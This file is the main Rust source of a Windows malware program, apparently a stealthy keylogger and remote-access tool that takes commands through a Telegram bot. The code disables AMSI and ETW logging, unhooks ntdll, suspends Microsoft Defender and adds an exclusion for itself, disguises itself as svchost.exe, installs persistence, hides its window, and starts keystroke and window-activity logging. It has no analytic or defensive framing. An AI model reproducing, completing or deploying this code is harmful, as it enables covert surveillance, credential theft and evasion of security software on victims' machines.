#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // mutex single-instance
    unsafe {
        use windows::Win32::System::Threading::{OpenMutexW, CreateMutexW, SYNCHRONIZATION_ACCESS_RIGHTS};
        use windows::core::w;

        if OpenMutexW(
            SYNCHRONIZATION_ACCESS_RIGHTS(0x00100000),  // SYNCHRONIZE
            false,
            w!("Global\\binevinline-mutex"),
        ).is_ok() {
            return;
        }
        if let Ok(h) = CreateMutexW(None, true, w!("Global\\binevinline-mutex")) {
            std::mem::forget(h);
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl.clone());
    features::window_tracker::start_window_tracker(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
